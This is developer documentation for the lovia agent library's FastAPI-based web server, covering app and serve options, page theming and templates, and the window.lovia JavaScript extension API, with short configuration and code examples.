# Web server

The Web package is built on FastAPI. `create_app()` builds the ASGI
application and holds every serving option; `serve()` runs it under uvicorn.

```bash
pip install "lovia[web]"
```

```python
from lovia import Agent
from lovia.web import create_app, serve

agent = Agent(name="assistant", model="<model>")
serve(create_app(agent, db_path="lovia.db"), host="127.0.0.1", port=8000)
```

`lovia web init myapp` starts a project around `create_app`: `app.py` serves
an agent with one tool, `test_app.py` tests it offline
([Testing a web app](testing.md#testing-a-web-app)), and `ui/` is the
[page's customization directory](#customizing-the-page). Run it with
`LOVIA_MODEL=<model> lovia web --app app:app --reload`.

## Two ways in

There are two functions that build an app, and they answer different needs:

- **`create_app(agent)` serves the agent you built, as you built it.** Its
  defaults follow the core library and decide nothing for you; the page shows
  what your agent can use. Everything on this page below is about it.
- **`default_app(...)` is the app `lovia web` serves** — the ready-made
  assistant, configured in the browser and saved in a home directory. The
  command line is a thin wrapper over it, so anything `lovia web` does, this
  does; `customize` adds what a flag can't.

```python
from lovia import tool
from lovia.web import default_app, serve


@tool
def order_status(order_id: str) -> str:
    """Look up an order."""
    return "shipped"


def customize(agent):
    return agent.clone(tools=[*agent.tools, order_status])


serve(default_app(workspace=".", customize=customize))
```

| | `default_app()` / `lovia web` | `create_app(agent)` |
| --- | --- | --- |
| The agent | Built from `config.json`: skills, memory, todos, web search, scheduled runs, background subagents, a workspace | Yours |
| Settings (models, assistant, skills, MCP, web search), the model chip, first-run setup | Yes | No — you configure in code |
| The project's `AGENTS.md` and `.agents/skills`, per chat | Yes | With `WorkspaceSwitch(agent_for=)` |
| Permission-mode chip | Every mode the launch allows | With `workspaces=WorkspaceSwitch()` |
| Max turns / follow-ups / approval timeout | `500` / on / 60 s | `200` / off / none |
| Chat history | `<home>/lovia.db` | `./.lovia/<agent>.db` |

`default_app(*, home="~/.lovia", workspace=".", readonly=False,
lock_workspace=False, db_path=None, originals=True, customize=None, ...)`: the
first five are the command line's own switches (`--home`, `DIR` or
`--no-workspace` for `None`, `--readonly`, `--lock-workspace`, `--db`).
`originals=False` keeps no earlier versions of the files a chat changes. The
rest — `title`, `budget`, `max_background_runs`,
`token`, `auth`, `desktop`, `ui`, `cors_origins`, `lifespan`, `run_deps`, `tracer` — are
`create_app`'s, with the same meaning; a save in Settings leaves them as given.

`customize(agent)` is handed each agent the configuration builds — the
assistant, `lovia`, and its background child, `lovia.sub` — and returns the
one to serve, under the same name. It runs at start and again after every save
in Settings. Add tools, plugins, hooks or instruction fragments; the base
`instructions` are rebuilt for each chat from Settings and the project's
`AGENTS.md`, so replacing that text doesn't stick. To give only one of the two
something, branch on `agent.name`.

Don't change an agent's `model` here. Models belong to **Settings → Models**:
a chat's own pick, a subagent's model and the compaction window are all worked
out from the profiles there, and none of them knows about a model the hook
swapped in. To fix the model in code, build the agent yourself and serve it
with `create_app`.

`lovia web --app mymodule:app` serves an app built either way, so a customized
`default_app` keeps the command line's `--host`, `--port` and logging flags.
While you develop it, add `--reload` to restart the server whenever its code
changes ([CLI options](web-ui.md#cli-options)).

## `create_app()` and `serve()`

`serve(target, *, host="127.0.0.1", port=8000, allowed_hosts=(), **uvicorn_kwargs)` runs an app
from `create_app()`, or builds one with the defaults when given an Agent (or a
`{name: agent}` mapping) directly — `serve(agent)` is the quickest start.
Server options such as `log_level`, `ssl_certfile`, `workers`, and `root_path`
([behind a proxy](#serving-under-a-path-prefix)) pass through to uvicorn. To
run the app under another ASGI server, skip `serve()`.

`create_app(agent_or_agents, ...)` options:

| Option | Default | Description |
| --- | --- | --- |
| `agent_or_agents` | required | One Agent or a `{name: agent}` mapping; the first is the default, for a request that names none |
| `db_path` / `store` / `session` | `./.lovia/<agent>.db` | Transcript and chat metadata storage |
| `max_turns` / `budget` / `retry` / `context_policy` | `200` / `None` / `None` / `None` | Settings applied to every served Run; `max_turns` may also be a `{name: n}` mapping, one per agent (`200` for any left out). A background subagent task runs on its `Subagents` plugin's own `max_turns` / `budget` where it sets them, and on these where it doesn't |
| `tracer` | `None` | Span recorder for served Runs |
| `titles` / `title_model` | `True` / Agent model | Generate conversation titles in the background |
| `followups` / `followup_model` | `False` / Agent model | Suggest follow-up questions after a reply (see below) |
| `transcribe` | `None` | Speech-to-text for [voice input](#voice-input) (experimental) |
| `suspend_after` | `None` | Suspend a run whose approval card is unanswered after N seconds: it keeps its checkpoint and frees its slot, and answering the card resumes it |
| `question_channel` | `None` | The `HumanChannel` your `ask_human` tool was built with; its questions render as cards in the chat (see [Questions from the Agent](web-ui.md#questions-from-the-agent)) |
| `max_background_runs` | `8` | Concurrent supervised Runs; excess starts return 429 |
| `scheduler_poll` | `1.0` | Seconds between checks for due [schedules](#scheduling) |
| `wire_subagents` | `True` | Run the tasks of a `Subagents` Plugin left on its default execution mode under the server's supervision (see [Background subagents](web-ui.md#background-subagents)); `False` leaves every Plugin as configured |
| `workspaces` | `None` | A `WorkspaceSwitch`: each chat picks its own directory and permission mode (see [below](#per-chat-directories-and-permission-modes)) |
| `ui` | `True` | `False` serves the API only; a `ChatUI` customizes the bundled page (below) |
| `cors_origins` | `None` | Allowed browser origins; unset sends no CORS headers |
| `token` / `auth` | `None` | Bearer-token guard for business API routes, or your own FastAPI dependency (see below) |
| `desktop` | `None` | [Show in Finder / Open in editor](web-ui.md#images-and-files), which act on the server's own machine: `None` offers them when the app has neither `token` nor `auth` (a personal app on loopback), `False` never. `True` with `token` or `auth` is refused |
| `lifespan` | `None` | Your own resources' lifespan, as for `FastAPI(lifespan=...)` (see below) |
| `run_deps` | `None` | Builds each run's `RunContext.deps` from the page's context and the request's identity (see [Run deps](#run-deps)) |
| `title` | `"lovia"` | Page title and the API's reported title |
| `config_runtime` | `None` | Internal: the Settings page's configuration API, which `default_app()` passes. Leave it unset; call [`default_app()`](#two-ways-in) for an app that Settings configures |

`create_app` sets the app's FastAPI `lifespan` itself, to start and stop its
scheduler and wind down live runs. Pass your own as `lifespan=` to open
resources your tools use — a database pool, an HTTP client — with the app.
Yours wraps lovia's: the resources are up before the first run and close only
after live runs wound down. State you yield reaches `request.state`.

```python
from contextlib import asynccontextmanager

@asynccontextmanager
async def lifespan(app):
    await db.connect()
    yield
    await db.close()

app = create_app(agent, lifespan=lifespan)
```

`ChatUI` options, for `ui=ChatUI(...)`:

| Option | Default | Description |
| --- | --- | --- |
| `welcome_title` / `welcome_description` | lovia's copy, in the user's language | The welcome (the blank chat state)'s copy; the description may be a list of short lines. A value set here is one string, shown in every language: for copy per language, leave these unset and set `messages[lang]["welcome.title"]` / `["welcome.description"]` (see [Wording and languages](#wording-and-languages)) |
| `welcome_examples` | `()` | Clickable starter prompts on the welcome (clicking fills the composer) |
| `login_url` | `None` | Where a signed-out user goes under `auth=` (see [Authentication](#authentication)) |
| `assets` | `None` | Your UI directory: an `index.html` override, stylesheets, images, scripts (see [Customizing the page](#customizing-the-page)) |
| `scripts` | `()` | JS modules the page imports before it starts, e.g. component renderers (see [Extension scripts](#extension-scripts)) |
| `styles` | `()` | Stylesheets loaded after the bundled one |
| `logo` / `favicon` | `None` | An image replacing the sidebar's title / the tab icon |
| `messages` | `{}` | UI strings per language: overrides, extra languages, and keys for your own template (see [Wording and languages](#wording-and-languages)) |
| `default_lang` | `None` | The language for a user who hasn't picked one in Settings; `None` follows the browser |

```python
from lovia.web import ChatUI, create_app

app = create_app(
    agent,
    title="Acme",
    ui=ChatUI(welcome_title="Ask Acme", welcome_examples=["Summarize today's tickets"]),
)
```

Transcripts, chat metadata and run checkpoints share one SQLite file, opened in
**WAL mode** so the UI's reads never wait behind a checkpoint write. An existing
database migrates on first open. Its `<name>.db-wal` and `<name>.db-shm`
companions exist only while a connection is open, and the last one to close
folds the WAL back into the database — so copy all three from a running server,
but a stopped one still leaves a single file. On a filesystem without shared
memory (some network mounts) SQLite declines WAL and logs a warning, keeping the
old journal mode; pass `store=ChatStore.sqlite(path, wal=False)` to opt out up
front.

For endpoint contracts and the `ChatStore` interface, see
[HTTP API](http-api.md).

## Customizing the page

Keep your files in one directory and point `ChatUI(assets=...)` at it.
`lovia web init-ui ui` starts one: an `index.html` listing every block, a
`theme.css` listing every token with its default, and a type-checked
`extension.js` — all commented out, so the scaffold alone changes nothing —
plus `lovia.d.ts`, [its types](#extension-scripts).

```text
ui/
├── index.html    # optional: extends the bundled page, fills its blocks
├── theme.css
├── logo.svg
├── favicon.png
└── acme.js
```

```python
from lovia.web import ChatUI, create_app

app = create_app(
    agent,
    title="Acme",
    ui=ChatUI(
        assets="ui",
        styles=["theme.css"],
        logo="logo.svg",
        favicon="favicon.png",
        scripts=["acme.js"],
    ),
)
```

lovia serves the directory at `<app>/ui/`. Every file in it is public except
templates (`*.html`) and dotfiles, and each load revalidates it, so an edit
shows on the next reload without a restart. Each name in `scripts`, `styles`,
`logo` and `favicon` is one of:

- a file in `assets` — `"theme.css"`;
- a path on the app — `"/brand/theme.css"`, for files you serve yourself; it
  keeps working under a [path prefix](#serving-under-a-path-prefix);
- a URL — `"https://cdn.example.com/theme.css"`.

Beyond those files, you build on the page through a few public surfaces, each
with its own job:

| Surface | What it's for |
| --- | --- |
| [Template blocks](#template-blocks) | Your own markup at fixed places: links, a control by the composer, a notice |
| [Design tokens](#styling) | Colors, fonts, radii, shadows, spacing |
| [`data-theme` on `<html>`](#styling) | `"light"` or `"dark"`, the theme on screen: scoping your tokens and rules to one |
| [`data-part` attributes](#styling) | Targeting a region from your CSS: hiding or restyling it |
| [`data-i18n` keys](#wording-and-languages) | Wording and languages |
| [`window.lovia`](#extension-scripts) | Your scripts; talking to the API |

Everything else — class names, element ids, the JavaScript modules — is
internal and may change between releases. `lovia web contract` prints these
surfaces' names as JSON (see [Stability](stability.md#covered)).

Two runnable examples put these together: `examples/32_web_branding.py` brands
the page (logo, tokens, blocks, wording, an added language), and
`examples/33_web_extensions.py` extends its behavior through `window.lovia`
(tool cards, events, actions).

### Template blocks

An `index.html` in `assets` replaces the page. Extend the bundled one and fill
only the blocks you need:

```html+jinja
{# ui/index.html #}
{% extends "lovia/index.html" %}

{% block sidebar_nav %}
<a href="/help" data-i18n="acme.help">Help center</a>
{% endblock %}

{% block welcome %}
{{ super() }}
<p class="acme-notice">Scheduled maintenance tonight at 22:00.</p>
{% endblock %}

{% block sidebar_footer %}
<a class="signout" href="/logout">Sign out</a>
{% endblock %}
```

| Block | Where it renders |
| --- | --- |
| `head` | End of `<head>`: meta tags, preloads |
| `sidebar_header` | Top of the sidebar; wraps the title (or `logo`), so filling it replaces both — a logo with a name beside it, say |
| `sidebar_nav` | End of the sidebar's navigation, under Scheduled runs: links of your own |
| `sidebar_footer` | Bottom of the sidebar, under Settings: a user menu, a sign-out link |
| `topbar_actions` | Start of the top bar's button group |
| `composer_actions` | In the composer's bar under the message, beside the attach button: a mode switch, a picker |
| `welcome` | The blank chat state's content; `{{ super() }}` keeps the default title, description and examples. The page restores it on "New chat" |
| `body_end` | After the app's script: scripts of your own |

Links in `sidebar_nav` draw like the bundled items, and the one to the open
[view](#views) shows as current. Collapsed, the sidebar is a rail of icons:
a link with an `<svg>` in it stays there as its icon (give it a `title` for
the tooltip), one without waits for the full sidebar, as `sidebar_header`
and `sidebar_footer` do. To reference another file from `assets` in a template, use
`{{ url_for('ui-assets', path='banner.png').path }}` — it carries the path
prefix.

### Styling

The bundled `styles.css` sits in a cascade layer named `lovia`. Any rule in
your own stylesheet (outside a layer) beats every bundled rule, whatever the
selectors' specificity — no `!important` needed.

Retheme by overriding the design tokens at the top of `styles.css`. Each theme
has its own values, so set yours per theme; a token set on `:root` applies to
both. `--lv-accent-hover`, `--lv-accent-soft` and `--lv-accent-text` derive from
`--lv-accent`, so a new brand color is usually just `--lv-accent` — override a tint
only when it needs to differ:

```css
/* ui/theme.css */
[data-theme="light"] { --lv-accent: #6d28d9; }
[data-theme="dark"]  { --lv-accent: #a78bfa; }
:root { --lv-sans: "Inter", system-ui, sans-serif; --lv-radius: 8px; }
```

| Tokens | What they set |
| --- | --- |
| `--lv-bg`, `--lv-surface`, `--lv-surface-2`, `--lv-surface-3`, `--lv-border`, `--lv-border-strong` | Canvas, panels, cards, hover, and their borders |
| `--lv-sidebar-surface`, `--lv-sidebar-edge`, `--lv-sidebar-hover`, `--lv-sidebar-active` | The sidebar's background, its dividing edge, and its rows on hover and when selected |
| `--lv-ink`, `--lv-ink-2`, `--lv-muted`, `--lv-muted-2` | Text, from primary to faint |
| `--lv-accent`, `--lv-accent-hover`, `--lv-accent-soft`, `--lv-accent-text` | The brand color and its tints (the last three derive from `--lv-accent`) |
| `--lv-on-accent` | Send icon on the filled accent button. Set this per theme if a custom accent needs a different foreground for contrast. |
| `--lv-user-surface`, `--lv-user-border`, `--lv-user-shadow` | The user's message bubble |
| `--lv-diagram-paper` | The light paper diagrams draw on, in both themes |
| `--lv-chart-1`, `--lv-chart-2`, `--lv-chart-3`, `--lv-chart-4`, `--lv-chart-5`, `--lv-chart-6`, `--lv-chart-7`, `--lv-chart-8` | Chart series colors |
| `--lv-chart-text`, `--lv-chart-title`, `--lv-chart-axis`, `--lv-chart-grid` | A chart's labels, title, axis lines and grid lines (they default to the ink and border tokens) |
| `--lv-warn`, `--lv-warn-soft`, `--lv-warn-border`, `--lv-danger`, `--lv-danger-hover`, `--lv-danger-soft`, `--lv-danger-border`, `--lv-ok` | Status colors; `-soft` and `-border` are a warning's or an error's tinted fill and edge, `--lv-danger-hover` a danger button on hover |
| `--lv-shadow-xs`, `--lv-shadow-sm`, `--lv-shadow-md`, `--lv-shadow-lg` | Shadows, from a hairline lift to a floating panel's |
| `--lv-float-bg`, `--lv-float-border` | Menus and popovers: their frosted fill and edge |
| `--lv-sans`, `--lv-mono`, `--lv-serif` | Font stacks (`--lv-serif` is the message font when Settings → Appearance picks serif) |
| `--lv-radius-xs`, `--lv-radius-sm`, `--lv-radius`, `--lv-radius-lg`, `--lv-radius-xl` | Corner radii |
| `--lv-t-fast`, `--lv-t-med`, `--lv-t-slow`, `--lv-ease` | Transition durations and their easing curve |
| `--lv-sidebar-w`, `--lv-rail-w`, `--lv-topbar-h`, `--lv-content-w` | Sidebar width, its width collapsed to icons, the top bar's height, the transcript's reading width |

To target a region, select its `data-part`:

```css
[data-part="chat-menu"] { display: none; }                                /* no "⋯" chat menu in the top bar */
[data-part="tool"][data-tool="read_process_output"] { display: none; }   /* hide one tool's cards */
[data-part="turn"][data-role="user"] .lv-bubble { border-radius: 4px; }
```

The page's own class names all start with `lv-` and its tokens with `--lv-`, so
a utility framework in your extension (Tailwind's `.table` or `--radius-sm`,
say) can't restyle the page by accident. The class names themselves stay
internal; select regions by `data-part`.

| Region | `data-part` |
| --- | --- |
| Sidebar | `sidebar`, `sidebar-header`, `sidebar-toggle`, `sidebar-nav`, `new-chat`, `schedules`, `settings`, `sessions-label`, `sessions-search`, `sessions` |
| Top bar | `topbar`, `chat-title`, `topbar-actions`, `origin` (on a branch: back to the chat it was branched from), `chat-schedules` (the schedules that continue this chat; shown when it has any), `parent` (in a subagent task's chat: back to the main chat), `chat-menu` (the open chat's pin / rename / branch / export / delete), `files-toggle` |
| Views | `view` (the container an open [view](#views) draws in) |
| Conversation | `transcript`, `welcome`, `turn` (with `data-role="user"` or `"assistant"`), `tool` (with `data-tool="<tool name>"` and `data-status`: `running`, `awaiting` the user — a question — then `done` or `error`), `activity` (a run of consecutive reasoning / tool steps folded under one summary line, which names the latest step while the run works; it stays folded unless the user opens it), `message-actions` (a message's [actions](#message-actions); each button has `data-action="<id>"`), `files-changed` (the card at the end of a reply: the files its calls wrote) |
| Composer | `composer`, `todo-panel` (the plan line above the input: the agent's current step, opening to its [todo list](todo.md)), `task-approvals` (the approvals this chat's subagent tasks wait on, answered here), `mcp-pending` (the project's own MCP servers still to be turned on or off), `background-strip` (the line of text over the composer: how the chat's background work stands; it opens the Background tab), `read-only-note` (in a subagent task's chat: the line that stands where the message box does), `composer-tools` (the bar's left end: `attach` and the `composer_actions` block), `attach`, `agent-chip` (which agent a new chat uses; shown with more than one), `composer-end` (the bar's right end: the context ring, Stop and Send), `context-ring` |
| Elsewhere | `files-panel`, `background-list` (the panel's Background tab: the chat's tasks and commands); in Settings, `language` (the language row) |

Hiding a tool's cards never hides an approval request: those render apart from
the card.

### Wording and languages

The UI ships English and Chinese. `ChatUI(messages=...)` changes its wording,
adds languages, and labels your own template's elements:

```python
ui = ChatUI(
    default_lang="zh",
    messages={
        "en": {"composer.placeholder": "Ask Acme anything…", "acme.help": "Help center"},
        "zh": {"composer.placeholder": "问问 Acme…", "acme.help": "帮助中心"},
        "ja": {"composer.placeholder": "何でも聞いてください…", "nav.newChat": "新しいチャット"},
    },
)
```

- Keys are the ones in `lovia/web/static/js/core/i18n/en.js` (`nav.newChat`,
  `composer.placeholder`, …). A key you set under one of the UI's own prefixes
  that the UI doesn't have — a typo, or a string a release renamed — is logged
  as a warning in the browser console.
- A language the UI doesn't ship (`ja` above) becomes selectable in Settings;
  a string it lacks falls back to English.
- Keys under a prefix of your own (`acme.help`) label your template's elements
  through `data-i18n` (text), `data-i18n-title`, `data-i18n-aria` and
  `data-i18n-placeholder`. The element's own text stays when the active
  language has no string for its key.
- `default_lang` applies until the user picks a language in Settings, where
  "Automatic" returns to it. To keep users on one language, set it and hide
  the picker: `[data-part="language"] { display: none; }`.
- A script ships its own strings with
  [`lovia.addMessages`](#extension-scripts) instead.

### Extension scripts

`ChatUI(scripts=[...])` lists ES modules the page imports **before it starts**,
so whatever they register — a [component renderer](#ui-components), a
[tool card](#tool-cards) — is in place for the first render. They reach the
page through `window.lovia`, its one public script API; the other modules are
internal. They moved into feature folders after 0.9.360:
[Web UI modules](web-js-layout.md) maps each old path to its new one.

| `window.lovia` | Description |
| --- | --- |
| `version` | The lovia version serving the page, for feature checks |
| `ready` | A promise that settles once the app's start is over: the page is wired up, the first chat-list request and the chat in the URL have loaded or failed, and the [view](#views) in the URL is open. It stays pending if the page finds the user signed out |
| `state` | A frozen snapshot: `sessionId` (null for a new chat), `agent`, `theme`, `lang`, `busy` (a run is streaming in), `view` (the open [view](#views), or null), `workspaceRoot` (the chat's [directory](#per-chat-directories-and-permission-modes) — a new chat's pick — or null where chats have none), `mode` (the [permission mode](#per-chat-directories-and-permission-modes) it runs in: `"readonly"`, `"coding"`, `"trusted"`, or null when not known), `model` (the model id it runs on, or null). Read it again for the current one; it is the same object until a field changes, and the `state` [event](#events) says when |
| `on(event, fn)` | Listen for an [event](#events); returns a function that stops listening |
| `send(text)` | Send `text` as the user; while a run streams it is queued for the next turn |
| `setDraft(text)` | Put `text` in the composer for the user to edit and send |
| `newChat()` / `openChat(id)` | Show a new chat / chat `id`, closing any view |
| `toast(text, { type, timeout, action })` | A transient notice; `type` is `"info"` (default) or `"error"`; `timeout` is 1–2147483647 ms, or `0` to keep it until clicked; `action: { label, run }` adds a button that runs `run` and dismisses the notice |
| `fetch(path, init)` | `fetch` for an app route — yours, or one of the [HTTP API](http-api.md)'s: `path` starts with `/` and gets the [path prefix](#serving-under-a-path-prefix); a 401 gets the page's sign-in handling |
| `url(path)` | The URL of an app path, path prefix included — for `<img src>`, `EventSource`, links |
| `t(key, params)` | A UI string in the page's language, including your [own keys](#wording-and-languages) |
| `addMessages(lang, strings)` | Add or override UI strings for `lang` from a script, as [`ChatUI(messages=)`](#wording-and-languages) does — but it adds no language: strings for one the page doesn't have are kept, never shown. Marked elements (`data-i18n`, …) of those keys take them at once; other text already drawn keeps its words, so call it at your script's top level |
| `registerRenderer(kind, renderer)` / `getRenderer(kind)` | [UI components](#ui-components) |
| `registerToolCard(name, card)` | [Tool cards](#tool-cards) |
| `registerMessageAction(id, action)` / `refreshMessageActions()` | [Message actions](#message-actions) |
| `registerCommand(name, command)` | [Commands](#commands) |
| `registerView(id, view)` / `openView(target)` / `closeView()` | [Views](#views) |
| `provideContext(key, fn)` | Add `key` to the context runs start with, read from `fn()` at send time — see [Run deps](#run-deps) |

Every `register*` call, `provideContext` and `addMessages` return a function
that undoes it, like `on`. Undoing brings back what it replaced under the same key (a
built-in renderer you wrapped, an earlier view), whatever order the undos
come in.

Every `register*` call checks its object the same way: a field it doesn't
know throws a `TypeError` naming it (a typo like `snapshop` fails at once
instead of being ignored), and what it keeps is a frozen shallow copy —
changing your object afterwards changes nothing, and `getRenderer` returns
that frozen copy. Pass a plain object (a class instance is refused), and keep
state in a closure, not on the object.

```js
// ui/acme.js
const { lovia } = window;

lovia.ready.then(() => {
  console.info(`Acme extensions on lovia ${lovia.version}`);
});

// A button the template put in the composer_actions block.
document.getElementById('acme-summarize')?.addEventListener('click', () => {
  lovia.send(lovia.t('acme.summarizePrompt'));
});
```

Don't `await lovia.ready` at the top level of a script: the page waits for your
script before it starts, so the two would wait on each other until the
5-second limit below. A script that fails to load shows an error toast, and the
page starts without it. One still loading after 5 seconds stops holding up the
start; it keeps loading and registers when it lands. Scripts are your own code,
with the page's full privileges, so self-host third-party code in `assets`
rather than loading it from someone else's CDN.

For editor completion and type checks, reference the declarations shipped with
lovia. `lovia web init-ui` copies them into your directory as `lovia.d.ts`,
so the reference is relative and works on every machine you commit it to; after
upgrading lovia, `lovia web init-ui ui --types` refreshes the copy. It is
served with the rest of `assets`, which is harmless: the same file is public
in lovia's own static files.

```js
// @ts-check
/// <reference path="./lovia.d.ts" />
```

The file declares every public type as a global prefixed `Lovia` —
`LoviaApi`, `LoviaRenderer`, `LoviaToolCard`, `LoviaView`, `LoviaCommand`, … —
and stands on its own, so a TypeScript project (strict, no `allowJs`) can
include it too.

### Events

Events describe what the page on screen does, and `lifecycle` what the server
reports. A listener that throws is logged and doesn't stop the others.

| Event | Payload | When |
| --- | --- | --- |
| `chat` | `{ sessionId }` | Another chat is on screen (`null`: a new one); also when a new chat gets saved |
| `agent` | `{ agent }` | The user picked another agent |
| `run-start` | `{ sessionId }` | A run began streaming into the chat: sent, or reattached after a reload |
| `run-end` | `{ sessionId, status, usage }` | The chat stopped streaming it. `status`: `done` (answered), `error`, `cancelled` (stopped by the user), `detached` (the user switched chats or the connection dropped; the run may go on server-side), or `waiting` (the run suspended on an approval card; answering the card resumes it). `usage` is the answered run's token usage, else `null` |
| `theme` | `{ theme }` | Light or dark took effect |
| `view` | `{ view }` | A [view](#views) opened (`'exec/perf'`), or the chat came back (`null`) |
| `state` | the new `lovia.state` | A field of `lovia.state` changed. Changes made together give one event, sent once the page's task is over — after the events above that the change raised |
| `lifecycle` | `{ event, data }` | An event of the server's [lifecycle stream](http-api.md#lifecycle-events), after the page's own handling: `event` is its name (`run_finished`, `session_created`, …; ignore one you don't know), `data` its payload. `event: 'open'` (`data: null`): the stream (re)connected, and what happened while it was down was not sent — refetch what you show. None come while the stream is down, nor where the page polls instead (no `EventSource`, or the browser gave up on the stream) |

```js
lovia.on('run-end', ({ status, usage }) => {
  if (status === 'done') analytics.track('reply', { tokens: usage?.total_tokens });
});
lovia.on('lifecycle', ({ event }) => {
  if (event === 'open' || event === 'run_finished') refreshDashboard();
});
```

### Tool cards

Every tool call shows as a card: its name and arguments on one line, the
parameters and result inside. `registerToolCard` changes how a tool's cards
read — useful for the tools you don't control (MCP servers, say), and for
end-user deployments where `order_status(id: …)` means nothing to the reader.
lovia's own tools already read this way — "Read file a.md", "$ ls -la",
"Web search “…”" — and a card you register, the `'*'` fallback included, takes
precedence over theirs:

```js
// One line in place of name(args), for every tool without a card of its own;
// null hands over to the next card (lovia's line for its own tools), and in
// the end keeps name(args).
const labels = { order_status: 'Looking up an order' };
lovia.registerToolCard('*', { summary: (tool) => labels[tool.name] ?? null });

lovia.registerToolCard('web_search', {
  summary: (tool) =>
    tool.status === 'done' ? `Searched “${tool.args?.query}”` : `Searching “${tool.args?.query}”…`,
  // Draw the card's body; called again on every change of `tool`.
  render(el, tool) {
    if (tool.status !== 'done') return;
    const list = document.createElement('ol');
    for (const hit of JSON.parse(tool.result).results ?? []) {
      const link = document.createElement('a');
      link.href = hit.url;
      link.target = '_blank';
      link.textContent = hit.title; // never innerHTML: tool output is untrusted
      const item = document.createElement('li');
      item.append(link);
      list.append(item);
    }
    el.replaceChildren(list);
  },
});
```

| `card` field | Description |
| --- | --- |
| `summary(tool)` | The card's one-line summary instead of `name(args)`; `null` or `undefined` falls through to the `'*'` card, then lovia's own line, then `name(args)`. Hovering shows the call it stands for |
| `render(el, tool, ctx)` | Draw the card's body into `el`. Same contract as a [component renderer](#ui-components) (`ctx`, an optional cleanup function), and the raw result stays one "Source" toggle away |
| `snapshot(tool, ctx)` | Static HTML for the chat's HTML export |

- `tool` is a frozen snapshot of the call: `id`, `key` (the card's own number,
  unique in the page — some providers reuse `id`s), `name`, `args` (parsed; absent
  when over 256 KB or unparsable), `status` (`running`, `awaiting` the user,
  `done`, `error`), `result` (the output text, once settled), `isError`,
  `images`. A card's functions run again whenever it changes.
- The card for a tool's name wins over the `'*'` card, field by field: a card
  with only `summary` still gets the `'*'` card's `render`.
- A result that is itself a [UI component](#ui-components) keeps drawing as
  that component; the card's `summary` still applies.
- Hiding a tool's cards is CSS's job (`[data-part="tool"][data-tool="…"]`, see
  [Styling](#styling)), not a registered card's.
- Kinds starting with `lovia.` are lovia's own: `registerRenderer` and
  `ui_result` reject them.

### Message actions

`registerMessageAction(id, action)` adds a button to the messages' footers,
beside copy: rate an answer, report it, save it to notes. lovia keeps none of
that data — the action calls a route of your own:

```js
const ratings = new Map(); // ref → 'up' | 'down', for the chat on screen

lovia.registerMessageAction('rate-up', {
  label: 'Good answer',
  icon: '👍',
  when: (msg) => msg.role === 'assistant' && msg.ref !== null,
  pressed: (msg) => ratings.get(msg.ref) === 'up',
  async run(msg) {
    const res = await lovia.fetch('/feedback', {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ session_id: msg.sessionId, ref: msg.ref, rating: 'up' }),
    });
    if (!res.ok) throw new Error('Could not save the rating'); // shown as a toast
    ratings.set(msg.ref, 'up');
    lovia.refreshMessageActions(); // draw it pressed
  },
});
```

| `action` field | Description |
| --- | --- |
| `label` | The tooltip and accessible name |
| `icon` | A built-in icon name, SVG markup, or text such as an emoji; the label when absent |
| `when(msg)` | Whether `msg` shows the action; every message when absent |
| `pressed(msg)` | Draw the button pressed (`aria-pressed`), e.g. a rating already given |
| `run(msg)` | Called on a click; may be async, and the button is disabled until it settles. An error it throws shows as a toast |

- `msg` is a frozen snapshot: `sessionId`, `role` (`user` or `assistant`),
  `text` (Markdown, what copy takes), and `ref`.
- `ref` names a user message — `"<run_id>:<n>"` — and a reply carries the
  `ref` of the message it answers, so `(sessionId, ref)` is the key for data
  you keep about a message. It survives reloads, and it never names another
  message: rewinding cuts a message's ref out for good, so an edited question
  or a regenerated answer gets a new one, and an old rating never lands on new
  text.
- `ref` is `null` until the server names the message: when its run finishes,
  or on the next load of the chat for a run that failed or was stopped (and
  for every run when the chat store keeps no checkpoints).
  `when: (msg) => msg.ref !== null` holds an action back until then; one that
  needs no ref (quote, translate) shows at once.
- Actions show on settled messages: none on a reply still streaming in or a
  message still queued.
- `when` and `pressed` are asked when a footer is drawn. After the state they
  read changes (a rating saved, ratings fetched for the chat that came on
  screen), call `lovia.refreshMessageActions()`. Registering under an `id`
  again replaces the action; the function `registerMessageAction` returns
  removes it, bringing back the one it replaced.

`examples/35_web_feedback.py` is a complete version: 👍 / 👎 on answers kept
in SQLite by its own routes, a report page, and a Quote action.

### Commands

`registerCommand(name, command)` adds a slash command to the composer. A
message that starts with `/name` runs it in the page and is not sent to the
model; the `/` menu lists commands ahead of the chat's skills.

```js
lovia.registerCommand('ticket', {
  description: 'Open a support ticket for this chat',
  argument: 'Subject',
  when: () => lovia.state.sessionId !== null,
  async run({ args, sessionId }) {
    const res = await lovia.fetch('/tickets', {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ session_id: sessionId, subject: args }),
    });
    if (!res.ok) throw new Error('Could not open the ticket'); // shown as a toast
    lovia.toast('Ticket opened');
  },
});
```

| `command` field | Description |
| --- | --- |
| `description` | One line, shown beside the name in the menu |
| `argument` | What goes after the name — a placeholder such as `Subject`. With one, picking the command from the menu leaves `/name ` to finish and send; without, it runs on the pick, leaving any text after the name in the composer — and a message with more after the name is sent as a message, not run |
| `when()` | Whether the command is offered now; always when absent |
| `run({ args, sessionId })` | `args` is the text after the name, trimmed; `sessionId` is `null` in a new chat. May be async; an error it throws shows as a toast |

- `name` is lower-case letters, digits and `-`, starting with a letter. Registering a name again
  replaces the command — a built-in included (`/review`, `/branch`; each shows
  only where it applies) — and the function `registerCommand` returns brings
  the earlier one back.
- A command that should *say* something to the model calls `lovia.send(text)`
  — that is all `/review` does, with a prompt of its own. One that should
  prefill the composer calls `lovia.setDraft(text)`.
- A command wins over a skill of the same name: the message never reaches
  the model. A `/name` that is no command is sent as typed, where it may
  [name a skill](skills.md#calling-a-skill-by-name).

### Views

A view is a page of your own in the main area, in place of the chat: a
dashboard, a settings form, a list of records. Register it; `nav` puts a link
to it in the sidebar:

```js
lovia.registerView('dashboard', {
  title: 'Dashboard',
  nav: { icon: 'braces' },
  async render(el, ctx) {
    const res = await lovia.fetch('/acme/stats');
    el.replaceChildren(drawStats(await res.json(), { tab: ctx.path }));
    const off = lovia.on('theme', redrawCharts);
    return off; // called when the view closes or draws again
  },
});
```

| `view` field | Description |
| --- | --- |
| `title` | The top bar's title while the view is open |
| `nav` | `{ icon, label }`, both optional: a link to the view in the sidebar, drawn like the bundled items — after them and the template's `sidebar_nav` links, in the order the views were registered. `label` defaults to `title`. `icon` is the name of a built-in icon or SVG markup, as for a [message action](#message-actions); an item with no icon is left out of the collapsed sidebar. Undoing the registration removes the link |
